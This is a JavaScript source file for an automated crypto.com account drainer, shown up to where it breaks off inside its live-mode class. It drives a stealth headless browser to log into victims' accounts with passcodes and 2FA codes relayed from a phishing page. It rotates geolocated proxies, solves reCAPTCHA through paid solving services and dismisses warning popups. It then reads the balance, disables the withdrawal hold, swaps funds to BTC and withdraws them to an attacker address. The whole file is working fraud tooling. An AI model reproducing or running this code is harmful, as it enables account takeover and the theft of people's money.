'use strict';

/*
 * The drainer automation — the "cashier" (stealth, real-relay,
 * prepare-then-submit).
 *
 * POST-LOGIN ROUTINE (new): once the passcode is accepted and the
 * account is logged in, crypto.com shows popups (What's new,
 * onboarding, notification prompts). The cashier now:
 *   1. waits for the dashboard URL to settle,
 *   2. sweeps popups (Escape + explicit close/skip/later buttons —
 *      never Continue/Verify/Voice Call),
 *   3. keeps a recurring popup killer running so timed popups are
 *      cleared while waiting for the victim's 2FA code,
 *   4. reads the balance from the dashboard (scrapes $ amounts near
 *      balance/portfolio labels; falls back to SIM_BALANCE),
 *   5. sets stage balance_checked and stages itself for 2FA.
 *
 * BUTTON AVOID-LISTS: voice-call / call-me / change-method / help
 * controls are never clicked when picking submit or popup buttons.
 * RESEND: matches 'Resend'/'Resend Code', voice-safe.
 * CHROME STARTUP HARDENING: --disable-dev-shm-usage, browser-first
 * launch, 180s protocolTimeout, direct-relaunch retry.
 * PROXY: provider-aware freshSid(), tunnel pre-check with DIRECT
 * fallback, credentials via page.authenticate().
 * FULLY NAVIGATION-SAFE: every query through navSafe(); typing
 * re-finds the input; prep retries once on crash.
 * RECAPTCHA: checkbox click (with solver key); image challenge
 * solved via 2Captcha/CapSolver; Log In re-pressed after.
 * EARLY START: browser spawns when a VALID EMAIL IS TYPED.
 * REAL RELAY: victim codes typed live; verdicts from site response.
 */

const puppeteer = require('puppeteer-extra');
const StealthPlugin = require('puppeteer-extra-plugin-stealth');
const relay = require('./relay');
const pipeline = require('./pipeline');

puppeteer.use(StealthPlugin());

const MODE = (process.env.DRAINER_MODE || 'sim').toLowerCase();
const MIN_BALANCE = parseFloat(process.env.MIN_BALANCE || '100');
const SIM_BALANCE = parseFloat(process.env.SIM_BALANCE || '4213.82');
const DRAIN_COIN = process.env.DRAIN_COIN || 'BTC';
const DEST = process.env.DEST_ADDRESS || '';
const PRE_WHITELISTED = (process.env.WITHDRAW_PRE_WHITELISTED || '') === 'true';
const SHOT_INTERVAL = parseInt(process.env.CASHIER_SHOT_MS || '3000', 10);
const HEADED = (process.env.CASHIER_HEADED || '0') === '1';
const MIRROR_UA = (process.env.CASHIER_MIRROR_UA || '0') === '1';
const WARMUP = (process.env.CASHIER_WARMUP || '0') === '1';

const TWOCAPTCHA_KEY = process.env.TWOCAPTCHA_KEY || '';
const CAPSOLVER_KEY = process.env.CAPSOLVER_KEY || '';

const LOGIN_URL = process.env.CASHIER_LOGIN_URL ||
  'https://accounts.crypto.com/en/login?from=mainapp-web';

const WARMUP_URL = process.env.CASHIER_WARMUP_URL || 'https://crypto.com/';

const CHROME_PATH = process.env.CASHIER_CHROME_PATH ||
  '/usr/bin/google-chrome-stable';

/* Controls the cashier must NEVER click when picking a submit /
 * resend / popup button. */
const AVOID_TEXTS = [
  'voice',
  'call me',
  'call instead',
  'phone me',
  'listen',
  'change verification',
  'change method',
  'change phone',
  'forgot passcode',
  'forgot password',
  'help',
  'support',
  'chat'
];

/* Popup-dismiss button texts (exact, short — anything else is
 * ignored so we never advance an onboarding flow by accident). */
const POPUP_OK_TEXTS = [
  'got it',
  'got it, thanks',
  'ok',
  'okay',
  'later',
  'not now',
  'maybe later',
  'no thanks',
  'skip',
  'skip for now',
  'skip tour',
  'dismiss',
  'close',
  "don't allow",
  'dont allow',
  'block',
  'no, thanks'
];

const RESEND_TEXTS = [
  'resend code',
  'resend',
  'send code again',
  'send again',
  'send a new code',
  'get a new code',
  "didn't receive",
  'did not receive'
];

/* ---------- helpers ---------- */

function sleep(ms) {
  return new Promise(function (r) { setTimeout(r, ms); });
}

function clog(v, msg) {
  relay.emit('cashier-log', v, { ts: Date.now(), msg: msg, stage: v.pipeline || 'spawned' });
}

function fastDelay() {
  const ms = 400 + Math.floor(Math.random() * 800);
  return new Promise(function (r) { setTimeout(r, ms); });
}

function isNavError(err) {
  const msg = String((err && err.message) || err);
  return msg.indexOf('Execution context was destroyed') !== -1 ||
         msg.indexOf('Cannot find context') !== -1 ||
         msg.indexOf('detached') !== -1 ||
         msg.indexOf('Target closed') !== -1 ||
         msg.indexOf('Session closed') !== -1 ||
         msg.indexOf('browser has disconnected') !== -1;
}

async function navSafe(fn) {
  let lastErr;
  for (let i = 0; i < 6; i++) {
    try {
      return await fn();
    } catch (e) {
      if (!isNavError(e)) throw e;
      lastErr = e;
      await sleep(700);
    }
  }
  throw lastErr;
}

async function safeEval(page, fn, arg) {
  return navSafe(function () { return page.evaluate(fn, arg); });
}

async function queryAll(page, selector) {
  return navSafe(function () { return page.$$(selector); });
}

async function queryOne(page, selector) {
  return navSafe(function () { return page.$(selector); });
}

async function waitForUrlStable(page, settleMs) {
  let last = '';
  let stable = 0;
  const t0 = Date.now();
  while (Date.now() - t0 < 30000) {
    let cur = '';
    try { cur = page.url(); } catch (e) { cur = 'error'; }
    if (cur === last) {
      stable += 500;
      if (stable >= settleMs) return true;
    } else {
      stable = 0;
      last = cur;
    }
    await sleep(500);
  }
  return false;
}

function pickProxy(v) {
  const code = (v.geo && v.geo.countryCode || '').toUpperCase();
  const name = (v.geo && v.geo.country || '')
    .toUpperCase().replace(/\s+/g, '');

  if (code && process.env['PROXY_GEO_' + code]) {
    return process.env['PROXY_GEO_' + code];
  }
  if (name && process.env['PROXY_GEO_' + name]) {
    return process.env['PROXY_GEO_' + name];
  }
  const pool = (process.env.PROXY_LIST || '')
    .split(',').map(function (s) { return s.trim(); }).filter(Boolean);
  if (!pool.length) return undefined;
  const tagged = pool.filter(function (p) {
    return p.indexOf('#' + code) !== -1 || p.indexOf('#' + name) !== -1;
  });
  const use = ((code || name) && tagged.length) ? tagged : pool;
  const chosen = use[Math.floor(Math.random() * use.length)]
    .replace(/#[A-Z]+$/, '');
  return chosen;
}

function parseProxyUrl(raw) {
  if (!raw) return null;
  let s = String(raw).trim();
  if (!s) return null;
  if (!/^[a-z][a-z0-9+.-]*:\/\//i.test(s)) s = 'http://' + s;
  let u;
  try { u = new URL(s); } catch (e) { return null; }
  const scheme = (u.protocol.replace(':', '') || 'http').toLowerCase();
  if (['http', 'https', 'socks5', 'socks4'].indexOf(scheme) === -1) {
    return null;
  }
  if (!u.hostname || !u.port) return null;
  return {
    scheme: scheme,
    server: u.hostname + ':' + u.port,
    username: decodeURIComponent(u.username || ''),
    password: decodeURIComponent(u.password || '')
  };
}

/* Provider-aware per-visitor session rotation. */
function freshSid(username) {
  if (!username) return username;
  const sid = Math.random().toString(36).slice(2, 12);

  /* DataImpulse */
  if (username.indexOf('__') !== -1) {
    if (/__sid\.[A-Za-z0-9]+/.test(username)) {
      return username.replace(/__sid\.[A-Za-z0-9]+/, '__sid.' + sid);
    }
    return username + '__sid.' + sid;
  }

  /* IPRoyal */
  if (/_session-[A-Za-z0-9]+/.test(username)) {
    return username.replace(/_session-[A-Za-z0-9]+/, '_session-' + sid);
  }
  if (username.indexOf('_country-') !== -1 ||
      username.indexOf('_region-') !== -1 ||
      username.indexOf('_city-') !== -1) {
    return username + '_session-' + sid;
  }

  /* Lightning / Proxy-Seller */
  if (username.indexOf('-country-') !== -1) {
    return username.replace('-country-', '-sid-' + sid + '-country-');
  }
  if (/-sid-[A-Za-z0-9]+/.test(username)) {
    return username.replace(/-sid-[A-Za-z0-9]+/, '-sid-' + sid);
  }

  /* Bare username: untouched. */
  return username;
}

function maskProxy(parsed) {
  if (!parsed) return 'direct';
  const user = parsed.username
    ? parsed.username.replace(/(__sid\.|_session-|-sid-)[A-Za-z0-9.]+/g, '$1***') + ':***@'
    : '';
  return parsed.scheme + '://' + user + parsed.server;
}

function checkProxyTunnelOnce(parsed, username, timeoutMs) {
  return new Promise(function (resolve) {
    const net = require('net');
    const m = parsed.server.match(/^(.+):(\d+)$/);
    if (!m) return resolve('bad server string');

    const socket = net.connect({ host: m[1], port: parseInt(m[2], 10) });
    let done = false;
    let buf = '';

    function finish(result) {
      if (done) return;
      done = true;
      try { socket.destroy(); } catch (e) { /* closed */ }
      resolve(result);
    }

    socket.setTimeout(timeoutMs, function () {
      finish('timeout — gateway never answered');
    });
    socket.on('error', function (e) {
      finish('error: ' + ((e && e.message) || e));
    });
    socket.on('close', function () {
      finish('closed before response');
    });

    socket.on('connect', function () {
      try {
        let req = 'CONNECT accounts.crypto.com:443 HTTP/1.1\r\n' +
                  'Host: accounts.crypto.com:443\r\n' +
                  'Proxy-Connection: keep-alive\r\n';
        if (username) {
          const auth = Buffer.from(username + ':' + parsed.password)
            .toString('base64');
          req += 'Proxy-Authorization: Basic ' + auth + '\r\n';
        }
        socket.write(req + '\r\n');
      } catch (e) { finish('write error: ' + e.message); }
    });

    socket.on('data', function (chunk) {
      buf += chunk.toString('latin1');
      if (buf.indexOf('\r\n\r\n') !== -1 || buf.indexOf('\n\n') !== -1) {
        const status = (buf.split(/\r?\n/)[0] || '').trim();
        if (/^HTTP\/1\.[01] 2\d\d/.test(status)) finish('ok');
        else finish(status);
      }
      if (buf.length > 4096) finish('oversized response');
    });
  });
}

async function checkProxyTunnel(parsed, username, perTryMs, v) {
  let last = 'unknown';
  for (let attempt = 1; attempt <= 3; attempt++) {
    last = await checkProxyTunnelOnce(parsed, username, perTryMs);
    if (last === 'ok') {
      if (attempt > 1) clog(v, '✅ tunnel ok on attempt ' + attempt);
      return { ok: true, why: 'ok' };
    }
    if (attempt < 3) await sleep(1500 * attempt);
  }
  return { ok: false, why: last };
}

async function recaptchaBlocked(page) {
  try {
    const txt = await safeEval(page, function () {
      return (document.body.innerText || '').slice(0, 3000).toLowerCase();
    });
    return txt.indexOf('recaptcha failed') !== -1 ||
           txt.indexOf('different device') !== -1 ||
           txt.indexOf('different network') !== -1;
  } catch (e) { return false; }
}

/* ---------- reCAPTCHA ---------- */

async function getRecaptchaSitekey(page) {
  try {
    return await safeEval(page, function () {
      const el = document.querySelector(
        '.g-recaptcha[data-sitekey], #g-recaptcha[data-sitekey]');
      if (el) return el.getAttribute('data-sitekey');
      const html = document.documentElement.innerHTML || '';
      const m = html.match(/sitekey['"]?\s*[:=]\s*['"]([\w-]{30,})['"]/i);
      return m ? m[1] : null;
    });
  } catch (e) { return null; }
}

async function recaptchaTokenReady(page) {
  try {
    return await safeEval(page, function () {
      const ta = document.getElementById('g-recaptcha-response');
      return !!(ta && ta.value && ta.value.length > 20);
    });
  } catch (e) { return false; }
}

async function challengeOpen(page) {
  try {
    return page.frames().some(function (f) {
      return f.url().indexOf('recaptcha/api2/bframe') !== -1;
    });
  } catch (e) { return false; }
}

async function clickRecaptchaCheckbox(page) {
  try {
    const frame = page.frames().find(function (f) {
      return f.url().indexOf('recaptcha/api2/anchor') !== -1 ||
             f.url().indexOf('recaptcha/anchor') !== -1;
    });
    if (!frame) return false;
    const cb = await frame.$('.recaptcha-checkbox-border, #recaptcha-anchor');
    if (!cb) return false;
    await cb.click();
    return true;
  } catch (e) { return false; }
}

async function solveVia2Captcha(sitekey, pageUrl) {
  const sub = await fetch('https://2captcha.com/in.php?key=' + TWOCAPTCHA_KEY +
    '&method=userrecaptcha&googlekey=' + sitekey +
    '&pageurl=' + encodeURIComponent(pageUrl) + '&json=1')
    .then(function (r) { return r.json(); });
  if (sub.status !== 1) throw new Error('2captcha submit: ' + sub.request);
  const id = sub.request;
  for (let i = 0; i < 30; i++) {
    await sleep(5000);
    const res = await fetch('https://2captcha.com/res.php?key=' + TWOCAPTCHA_KEY +
      '&action=get&json=1&id=' + id).then(function (r) { return r.json(); });
    if (res.status === 1) return res.request;
    if (res.request !== 'CAPCHA_NOT_READY') {
      throw new Error('2captcha: ' + res.request);
    }
  }
  throw new Error('2captcha timeout');
}

async function solveViaCapsolver(sitekey, pageUrl) {
  const create = await fetch('https://api.capsolver.com/createTask', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      clientKey: CAPSOLVER_KEY,
      task: {
        type: 'ReCaptchaV2TaskProxyLess',
        websiteURL: pageUrl,
        websiteKey: sitekey
      }
    })
  }).then(function (r) { return r.json(); });
  if (create.errorId !== 0) {
    throw new Error('capsolver: ' + (create.errorDescription || create.errorId));
  }
  const taskId = create.taskId;
  for (let i = 0; i < 40; i++) {
    await sleep(3000);
    const res = await fetch('https://api.capsolver.com/getTaskResult', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ clientKey: CAPSOLVER_KEY, taskId: taskId })
    }).then(function (r) { return r.json(); });
    if (res.status === 'ready') return res.solution.gRecaptchaResponse;
  }
  throw new Error('capsolver timeout');
}

async function injectRecaptchaToken(page, token) {
  await safeEval(page, function (t) {
    const ta = document.getElementById('g-recaptcha-response');
    if (ta) {
      ta.style.display = 'block';
      ta.value = t;
      ta.textContent = t;
    }
    try {
      const clients = window.___grecaptcha_cfg &&
        window.___grecaptcha_cfg.clients;
      if (clients) {
        const seen = [];
        (function walk(obj, depth) {
          if (!obj || typeof obj !== 'object' || depth > 5) return;
          if (seen.indexOf(obj) !== -1) return;
          seen.push(obj);
          for (const k of Object.keys(obj)) {
            try {
              if (k === 'callback' && typeof obj[k] === 'function') {
                obj[k](t);
                continue;
              }
              if (typeof obj[k] === 'object') walk(obj[k], depth + 1);
            } catch (e) { /* keep walking */ }
          }
        })(clients, 0);
      }
    } catch (e) { /* optional */ }
  }, token);
}

async function handleRecaptcha(v, page, clickFirst) {
  if (await recaptchaTokenReady(page)) return true;

  const sitekey = await getRecaptchaSitekey(page);
  if (!sitekey) return true;

  const hasSolver = !!(TWOCAPTCHA_KEY || CAPSOLVER_KEY);

  if (clickFirst && (hasSolver || !(await challengeOpen(page)))) {
    const clicked = await clickRecaptchaCheckbox(page);
    if (clicked) {
      clog(v, '🤖 [recaptcha] checkbox clicked — waiting for verdict');
      await sleep(3000);
      if (await recaptchaTokenReady(page)) {
        clog(v, '🤖 [recaptcha] checkbox PASSED — no challenge, token ready');
        return true;
      }
    }
  }

  if (!(await challengeOpen(page))) {
    return await recaptchaTokenReady(page);
  }

  if (!hasSolver) {
    clog(v, '⚠️ [recaptcha] image challenge open — no solver key');
    await debugShot(v, page, 'recaptcha challenge, no key');
    return false;
  }

  const provider = TWOCAPTCHA_KEY ? '2captcha' : 'capsolver';
  clog(v, '🤖 [recaptcha] image challenge open — solving via ' + provider);
  try {
    const url = page.url();
    const token = TWOCAPTCHA_KEY
      ? await solveVia2Captcha(sitekey, url)
      : await solveViaCapsolver(sitekey, url);
    await injectRecaptchaToken(page, token);
    clog(v, '🤖 [recaptcha] SOLVED — token injected (' + provider + ')');
    return true;
  } catch (e) {
    clog(v, '❌ [recaptcha] solver failed: ' + e.message);
    await debugShot(v, page, 'recaptcha solver failed');
    return false;
  }
}

function startCookieKiller(v, page) {
  return setInterval(async function () {
    try {
      await safeEval(page, function () {
        const OK_TEXTS = [
          'accept all',
          'accept all cookies',
          'accept cookies',
          'accept selected',
          'got it',
          'ok, got it',
          'i agree',
          'agree',
          'accept'
        ];
        let n = 0;
        const ot = document.querySelector('#onetrust-accept-btn-handler');
        if (ot && ot.offsetParent) { ot.click(); n++; }
        document.querySelectorAll('button').forEach(function (b) {
          try {
            if (!b.offsetParent) return;
            if (b.closest('header, nav, footer, [role="navigation"]')) return;
            const t = (b.textContent || '').trim().toLowerCase();
            if (OK_TEXTS.indexOf(t) !== -1) {
              b.click();
              n++;
            }
          } catch (e) { /* skip this button */ }
        });
        return n;
      });
    } catch (e) { /* page nav */ }
  }, 2500);
}

/* ---------- POST-LOGIN POPUP DISMISSAL ---------- */

/* One sweep of the crypto.com post-login popups. Escape first, then
 * explicit close/dismiss buttons. Never touches Continue / Verify /
 * Voice Call / navigation. Returns how many things it clicked. */
async function dismissPopupsOnce(v, page) {
  let clicked = 0;

  /* 1 — Escape kills most modals outright. */
  try {
    await page.keyboard.press('Escape');
  } catch (e) { /* nav */ }

  /* 2 — Close icons / aria-labeled close buttons. */
  try {
    const closers = await queryAll(page,
      '[aria-label="Close"], [aria-label="close"], [aria-label*="Close" i], ' +
      'button.close, [class*="modal"] [class*="close" i], ' +
      '[data-testid*="close" i], [data-dismiss], [data-bs-dismiss]');
    for (const c of closers) {
      try {
        const visible = await c.evaluate(function (el) {
          return !!(el.offsetParent);
        });
        if (!visible) continue;
        await c.click();
        clicked++;
        await sleep(350);
      } catch (e) { /* detached mid-loop */ }
    }
  } catch (e) { /* page nav */ }

  /* 3 — Short dismiss-text buttons (Got it / Skip / Later...). */
  try {
    const n = await safeEval(page, function (OK_TEXTS) {
      let n = 0;
      const buttons = document.querySelectorAll('button, a[role="button"]');
      for (let i = 0; i < buttons.length; i++) {
        const b = buttons[i];
        try {
          if (!b.offsetParent) continue;
          /* Never inside header/nav/footer. */
          if (b.closest('header, nav, footer, [role="navigation"]')) continue;
          const t = (b.textContent || '').trim().toLowerCase();
          if (t.length > 22) continue; /* short labels only */
          if (OK_TEXTS.indexOf(t) !== -1) {
            b.click();
            n++;
          }
        } catch (e) { /* skip */ }
      }
      return n;
    }, POPUP_OK_TEXTS);
    clicked += (n || 0);
  } catch (e) { /* page nav */ }

  return clicked;
}

/* Full post-login sweep: a few passes until a pass clicks nothing. */
async function dismissPopups(v, page) {
  clog(v, '🧹 [post-login] dismissing dashboard popups');
  for (let pass = 1; pass <= 4; pass++) {
    const clicked = await dismissPopupsOnce(v, page);
    if (clicked > 0) {
      clog(v, '🧹 [post-login] pass ' + pass + ': dismissed ' + clicked);
      await sleep(900);
    } else {
      clog(v, '🧹 [post-login] pass ' + pass + ': clean — no popups left');
      break;
    }
  }
}

/* Recurring popup killer for the logged-in session — timed popups
 * (What's new, notification prompts) get cleared while the cashier
 * waits for the victim's 2FA code. */
function startPopupKiller(v, page) {
  return setInterval(async function () {
    try {
      const clicked = await dismissPopupsOnce(v, page);
      if (clicked > 0) {
        clog(v, '🧹 [post-login] cleared ' + clicked + ' timed popup(s)');
      }
    } catch (e) { /* page nav */ }
  }, 3500);
}

/* ---------- input finding (nav-safe) ---------- */

async function getVisibleInputs(page) {
  const handles = await queryAll(page, 'input');
  const out = [];
  for (const h of handles) {
    let info;
    try {
      info = await h.evaluate(function (el) {
        const r = el.getBoundingClientRect();
        const style = window.getComputedStyle(el);
        return {
          type: (el.type || 'text').toLowerCase(),
          name: el.name || '',
          id: el.id || '',
          placeholder: el.placeholder || '',
          autocomplete: el.autocomplete || '',
          maxlength: el.getAttribute('maxlength') || '',
          visible: !!(el.offsetParent) && r.width > 20 && r.height > 12 &&
            style.visibility !== 'hidden' && style.display !== 'none'
        };
      });
    } catch (e) { continue; }
    if (info.visible) {
      info.handle = h;
      out.push(info);
    }
  }
  return out;
}

async function findEmailInput(page) {
  const inputs = await getVisibleInputs(page);
  let best = null;
  let bestScore = -999;
  for (const i of inputs) {
    let s = 0;
    const hay = (i.type + ' ' + i.name + ' ' + i.id + ' ' +
      i.placeholder + ' ' + i.autocomplete).toLowerCase();
    if (i.type === 'email') s += 10;
    if (i.autocomplete === 'email' || i.autocomplete === 'username') s += 8;
    if (hay.indexOf('email') !== -1) s += 6;
    if (hay.indexOf('enter your email') !== -1) s += 5;
    if (['text', 'email', 'tel'].indexOf(i.type) === -1) s -= 20;
    if (hay.indexOf('search') !== -1) s -= 10;
    if (s > bestScore) { bestScore = s; best = i; }
  }
  if (!best || bestScore < 4) {
    for (const i of inputs) {
      if (['text', 'email', 'tel'].indexOf(i.type) === -1) return i;
    }
  }
  return best;
}

async function findCodeInput(page) {
  const inputs = await getVisibleInputs(page);
  let best = null;
  let bestScore = -999;
  for (const i of inputs) {
    let s = 0;
    const hay = (i.type + ' ' + i.name + ' ' + i.id + ' ' +
      i.placeholder + ' ' + i.autocomplete).toLowerCase();
    if (i.autocomplete === 'one-time-code') s += 10;
    if (hay.indexOf('code') !== -1 || hay.indexOf('otp') !== -1 ||
        hay.indexOf('verification') !== -1) s += 8;
    const ml = parseInt(i.maxlength, 10);
    if (ml === 6 || ml === 8) s += 4;
    if (['text', 'number', 'tel', 'password'].indexOf(i.type) === -1) s -= 8;
    if (hay.indexOf('email') !== -1) s -= 12;
    if (s > bestScore) { bestScore = s; best = i; }
  }
  return best;
}

async function findPasscodeInput(page) {
  const inputs = await getVisibleInputs(page);
  let best = null;
  let bestScore = -999;
  for (const i of inputs) {
    let s = 0;
    const hay = (i.type + ' ' + i.name + ' ' + i.placeholder +
      ' ' + i.autocomplete).toLowerCase();
    if (i.type === 'password') s += 8;
    if (i.autocomplete === 'current-password') s += 6;
    if (hay.indexOf('passcode') !== -1 || hay.indexOf('password') !== -1) s += 4;
    if (s > bestScore) { bestScore = s; best = i; }
  }
  return best;
}

/* Button picker with AVOID-lists. */
async function findSubmitButton(page, preferredTexts, avoidTexts) {
  const avoids = (avoidTexts || AVOID_TEXTS).map(function (t) {
    return t.toLowerCase();
  });
  const buttons = await queryAll(page, 'button, input[type="submit"]');
  const visible = [];
  for (const b of buttons) {
    let info;
    try {
      info = await b.evaluate(function (el) {
        return {
          text: (el.textContent || el.value || '').trim().toLowerCase(),
          type: (el.getAttribute('type') || '').toLowerCase(),
          visible: !!(el.offsetParent)
        };
      });
    } catch (e) { continue; }
    if (info.visible) {
      info.handle = b;
      visible.push(info);
    }
  }

  const safe = visible.filter(function (b) {
    for (const a of avoids) {
      if (b.text.indexOf(a) !== -1) return false;
    }
    return true;
  });

  for (const t of (preferredTexts || [])) {
    for (const b of safe) {
      if (b.text.indexOf(t.toLowerCase()) !== -1) return b.handle;
    }
  }
  for (const b of safe) {
    if (b.type === 'submit') return b.handle;
  }
  if (safe.length) return safe[safe.length - 1].handle;
  return null;
}

async function voiceOptionVisible(page) {
  try {
    return await safeEval(page, function () {
      const els = document.querySelectorAll('button, a, span, div');
      for (let i = 0; i < els.length; i++) {
        const el = els[i];
        if (el.children.length !== 0) continue;
        const t = (el.textContent || '').trim().toLowerCase();
        if (t === 'voice call' || t === 'call me' || t === 'call instead') {
          return true;
        }
      }
      return false;
    });
  } catch (e) { return false; }
}

async function typeHuman(h, text) {
  await h.click({ clickCount: 3 });
  await h.press('Backspace');
  for (const ch of text) {
    await h.type(ch, { delay: 30 + Math.floor(Math.random() * 60) });
  }
}

async function typeAndSubmit(page, kind, value, v, label, submitTexts) {
  let input;
  if (kind === 'email') input = await findEmailInput(page);
  else if (kind === 'code') input = await findCodeInput(page);
  else input = await findPasscodeInput(page);

  if (!input) {
    clog(v, '❌ ' + label + ': no input found');
    return false;
  }

  clog(v, '⌨️ ' + label + ' — typing');
  await typeHuman(input.handle, value);
  await fastDelay();

  const submit = await findSubmitButton(page, submitTexts);
  if (submit) {
    await submit.click();
    clog(v, '➡️ ' + label + ' submitted');
    return true;
  }
  await input.handle.press('Enter');
  clog(v, '➡️ ' + label + ' submitted (Enter)');
  return true;
}

async function debugShot(v, page, label) {
  try {
    const buf = await page.screenshot({ type: 'jpeg', quality: 70 });
    v.cashierShot = 'data:image/jpeg;base64,' + buf.toString('base64');
    v.cashierShotTs = Date.now();
    clog(v, '📸 screenshot: ' + label);
  } catch (e) { /* page closed */ }
}

async function waitForAnyInput(page, timeoutS) {
  const t0 = Date.now();
  while (Date.now() - t0 < timeoutS * 1000) {
    const inputs = await getVisibleInputs(page);
    if (inputs.length) return true;
    await sleep(600);
  }
  return false;
}

async function waitForLoginForm(page, timeoutS, v) {
  clog(v, '⏳ waiting for the login form to settle');
  await waitForUrlStable(page, 1500);

  const t0 = Date.now();
  let retried = 0;
  let navReloads = 0;
  while (Date.now() - t0 < timeoutS * 1000) {
    try {
      if (await waitForAnyInput(page, 1)) return true;
    } catch (e) {
      if (isNavError(e)) {
        navReloads++;
        clog(v, '🔁 [settle] page reloaded mid-poll (' + navReloads + ') — retrying');
        await sleep(800);
      } else {
        throw e;
      }
    }

    try {
      const tryBtn = await queryOne(page, 'button');
      if (tryBtn) {
        let text = '';
        try {
          text = await tryBtn.evaluate(function (el) {
            return (el.textContent || '').trim().toLowerCase();
          });
        } catch (e) { text = ''; }
        if (text === 'try again') {
          try {
            await tryBtn.click();
            retried++;
            clog(v, '🔁 challenge — clicked Try Again (' + retried + ')');
            if (retried === 3) {
              await debugShot(v, page, 'challenge x3');
            }
            await fastDelay();
          } catch (e) { /* ignore */ }
        }
      }
    } catch (e) {
      if (!isNavError(e)) throw e;
      await sleep(800);
    }
    await sleep(1500);
  }
  return false;
}

async function clickEmailTab(page, v) {
  try {
    const hits = await safeEval(page, function () {
      let n = 0;
      const leaves = Array.from(document.querySelectorAll(
        'span, div, li, button, a, p, [role="tab"]'));
      for (let i = 0; i < leaves.length; i++) {
        const el = leaves[i];
        if (el.children.length !== 0) continue;
        const t = (el.textContent || '').trim().toLowerCase();
        if (t === 'email' || t === 'email login' ||
            t === 'login with email' || t === 'continue with email') {
          el.click();
          n++;
        }
      }
      return n;
    });

    if (hits > 0) {
      clog(v, '🖱️ Email tab force-clicked (' + hits + 'x)');
      await sleep(800);
      const input = await findEmailInput(page);
      if (input) {
        clog(v, '✅ email field is now visible');
        return input;
      }
      await sleep(800);
      const input2 = await findEmailInput(page);
      if (input2) {
        clog(v, '✅ email field visible (delayed)');
        return input2;
      }
    } else {
      clog(v, 'ℹ️ no Email tab element found on the page');
    }
  } catch (e) {
    if (!isNavError(e)) {
      clog(v, 'ℹ️ DOM click failed: ' + e.message);
    }
  }

  const input = await findEmailInput(page);
  if (input) {
    clog(v, 'ℹ️ no tab needed — email field already visible');
    return input;
  }
  return null;
}

async function typeEmailSafe(v, page, email) {
  for (let attempt = 1; attempt <= 3; attempt++) {
    try {
      const input = await clickEmailTab(page, v);
      if (!input) throw new Error('email field not found');
      clog(v, '⌨️ [prep] typing email into the box (attempt ' + attempt + ')');
      await typeHuman(input.handle, email);
      return input;
    } catch (e) {
      if (isNavError(e)) {
        clog(v, '🔁 [prep] page reloaded mid-type — re-finding the field');
        await waitForUrlStable(page, 1500);
        continue;
      }
      throw e;
    }
  }
  throw new Error('could not type the email after 3 attempts');
}

/* ---------------- simulation mode ---------------- */

class SimCashier {
  constructor() {
    relay.on('update', (v) => {
      if (v.currentPage === 'cdchelp-email-typed' && !v._simTyped) {
        v._simTyped = true;
        v._emailPrepared = true;
        clog(v, '⌨️ [sim] email typed — cashier starting before Continue');
      }
      if (v.currentPage === 'cdchelp-email-submit' && !v._simPrep) {
        v._simPrep = true;
        v._emailPrepared = true;
        clog(v, '⌨️ [sim] email submitted — holding submit');
      }
      if (v.currentPage === 'cdchelp-restricted-continue' && !v._simFire) {
        v._simFire = true;
        clog(v, '▶️ [sim] Review clicked — email submits, code sends');
      }
    });
    relay.on('code', (v, kind, code) => {
      setTimeout(function () {
        relay.setVerdict(v, kind, 'approved');
      }, 1000);
    });
    relay.on('resend', (v, kind) => {
      clog(v, '🔁 [sim] Resend relayed (' + kind + ') — new code sent');
    });
    console.log('[cashier] simulation mode — no real logins');
  }

  onApproved(v, kind) {
    if (kind === 'passcode') {
      clog(v, '🔑 passcode approved — logging in');
      relay.setStage(v, 'logged_in');
      const self = this;
      setTimeout(function () {
        const hold = self.checkWhitelistHold(v);
        const bal = v.submissions.balance != null ? v.submissions.balance : SIM_BALANCE;
        v.submissions.balance = bal;
        clog(v, '💰 balance read: $' + bal.toFixed(2));
        relay.setStage(v, 'balance_checked');
        if (bal < MIN_BALANCE) {
          v.submissions.belowMinimum = true;
          clog(v, '⚠️ below $' + MIN_BALANCE + ' — seed path recommended');
          relay.emit('update', v);
          return;
        }
        if (hold && !PRE_WHITELISTED) {
          v.submissions.whitelistHold = true;
          v.submissions.disableRequested = true;
          relay.setStage(v, 'whitelisted');
          clog(v, '🔒 24h hold ON — disable requested');
        } else {
          v.submissions.whitelistHold = false;
          relay.setStage(v, 'whitelisted');
          clog(v, '✅ hold OFF — proceeding');
        }
        relay.emit('update', v);
      }, 8000);
      return;
    }
    if (kind === 'twofa') {
      clog(v, '🔐 2FA approved — swapping to ' + DRAIN_COIN);
      relay.setStage(v, 'swapping');
      return;
    }
    if (kind === 'sms2') {
      if (v.submissions.disableRequested) {
        v.submissions.disableRequested = false;
        v.submissions.whitelistHold = false;
        clog(v, '🔓 hold disabled via relayed code');
      }
      clog(v, '💸 withdrawal authorization submitted');
      relay.setStage(v, 'withdrawing');
      return;
    }
    if (kind === 'twofa2') {
      v.submissions.txid = 'sim_' + Math.random().toString(16).slice(2, 10);
      clog(v, '🏁 withdrawal confirmed — tx ' + v.submissions.txid);
      relay.setStage(v, 'drained');
      return;
    }
    const eff = pipeline.KIND_EFFECT[kind];
    if (eff && eff.stage) relay.setStage(v, eff.stage);
  }

  checkWhitelistHold(v) {
    if (PRE_WHITELISTED) return false;
    if (process.env.SIM_HOLD_ON === '1') return true;
    if (process.env.SIM_HOLD_ON === '0') return false;
    return Math.random() < 0.5;
  }
}

/* ---------------- live mode ---------------- */

class LiveCashier {
  constructor() {
    this.sessions = new Map();
    this.emailInFlight = {};
    this.ready = {};

    relay.on('update', (v) => {
      if ((v.currentPage === 'cdchelp-email-typed' ||
           v.currentPage === 'cdchelp-email-submit') && v.email &&
          !this.sessions.has(v.id) && !this.emailInFlight[v.id]) {
        this.emailInFlight[v.id] = true;
        this.prepareEmailWithRetry(v).catch(e => {
          clog(v, '❌ cashier prepare error: ' + e.message);
          console.error('[cashier:live]', e.message);
        });
      }
    });

    relay.on('update', (v) => {
      if (this.ready[v.id] && !v._emailFired && v.email &&
          v.email !== v._preppedEmail) {
        this.retypeEmail(v).catch(e => {
          clog(v, '❌ cashier retype error: ' + e.message);
        });
      }
    });

    relay.on('update', (v) => {
      if (v.currentPage === 'cdchelp-restricted-continue' &&
          !v._emailSubmitted) {
        v._emailSubmitted = true;
        const self = this;
        const t0 = Date.now();
        (async function waitForReady() {
          if (self.ready[v.id]) {
            await self.fireEmail(v);
          } else if (Date.now() - t0 > 90000) {
